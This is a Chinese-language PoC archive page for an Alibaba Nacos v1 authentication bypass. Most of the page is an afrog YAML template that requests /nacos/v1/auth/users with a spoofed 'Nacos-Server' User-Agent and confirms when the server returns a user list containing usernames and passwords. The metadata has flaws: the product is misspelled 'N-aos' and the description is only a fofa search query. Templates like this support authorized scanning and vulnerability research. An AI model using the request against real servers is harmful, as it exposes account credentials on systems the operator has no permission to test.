---
title: 'nacos-user-list-unauthorized: Alibaba Nacos V1 Auth Bypass'
cve: ''
severity: 高危
type: ''
vendor: 阿里云
product: Alibaba N-aos
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/nacos-user-list-unauthorized.yaml
biupoc_url: https://poc.biu.life/ti/K8o7snbfQT2NTCpz6fz93pNNqV01W7ZAj1CbBQ3yjn3DdT6XSsywBNm-UExe_5GiNYBjlEtb21gEPCQWkFznh8Mdis2UIXR-b-NDuxK1sA
references:
- https://github.com/alibaba/nacos/issues/4701
- https://www.sentinelone.com/vulnerability-database/cve-2021-29441/
- https://nvd.nist.gov/vuln/detail/CVE-2021-29441
- https://www.acunetix.com/vulnerabilities/web/alibaba-nacos-authentication-bypass-cve-2021-29441/
- https://github.com/alibaba/nacos/issues/4593
- https://securitylab.github.com/advisories/GHSL-2020-325_326-nacos/
- https://www.tenable.com/plugins/nessus/154416
- https://github.com/chaitin/xray/blob/master/pocs/alibaba-nacos-v1-auth-bypass.yml
- https://medium.com/@Parag_Bagul/how-i-was-able-to-bypass-philips-authentication-c3bd3e1df9ff
- https://www.sentinelone.com/vulnerability-database/cve-2021-29442/
---

# nacos-user-list-unauthorized: Alibaba Nacos V1 Auth Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/K8o7snbfQT2NTCpz6fz93pNNqV01W7ZAj1CbBQ3yjn3DdT6XSsywBNm-UExe_5GiNYBjlEtb21gEPCQWkFznh8Mdis2UIXR-b-NDuxK1sA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Alibaba N-aos
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa app="NACOS"

## PoC

```yaml
id: nacos-user-list-unauthorized

info:
  name: Alibaba Nacos V1 Auth Bypass
  author: kmahyyg
  severity: high
  verified: true
  description: |-
    fofa app="NACOS"
  tags: alibaba,nacos,unauth
  created: 2023/07/07

rules:
  r0:
    request:
      method: GET
      path: /nacos/v1/auth/users?pageNo=1&pageSize=9
      headers:
        User-Agent: Nacos-Server
    expression: response.status == 200 && response.headers["content-type"].contains("application/json") && response.body.bcontains(b'"username":') && response.body.bcontains(b'"password":')
  r1:
    request:
      method: GET
      path: /v1/auth/users?pageNo=1&pageSize=9
      headers:
        User-Agent: Nacos-Server
    expression: response.status == 200 && response.headers["content-type"].contains("application/json") && response.body.bcontains(b'"username":') && response.body.bcontains(b'"password":')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_nacos-user-list-unauthorized-alibaba-nacos-v1-auth-bypass.yaml`](../../pocs/2025/2025_nacos-user-list-unauthorized-alibaba-nacos-v1-auth-bypass.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/nacos-user-list-unauthorized.yaml
- https://github.com/alibaba/nacos/issues/4701
- https://www.sentinelone.com/vulnerability-database/cve-2021-29441/
- https://nvd.nist.gov/vuln/detail/CVE-2021-29441
- https://www.acunetix.com/vulnerabilities/web/alibaba-nacos-authentication-bypass-cve-2021-29441/
- https://github.com/alibaba/nacos/issues/4593
- https://securitylab.github.com/advisories/GHSL-2020-325_326-nacos/
- https://www.tenable.com/plugins/nessus/154416
- https://github.com/chaitin/xray/blob/master/pocs/alibaba-nacos-v1-auth-bypass.yml
- https://medium.com/@Parag_Bagul/how-i-was-able-to-bypass-philips-authentication-c3bd3e1df9ff
- https://www.sentinelone.com/vulnerability-database/cve-2021-29442/
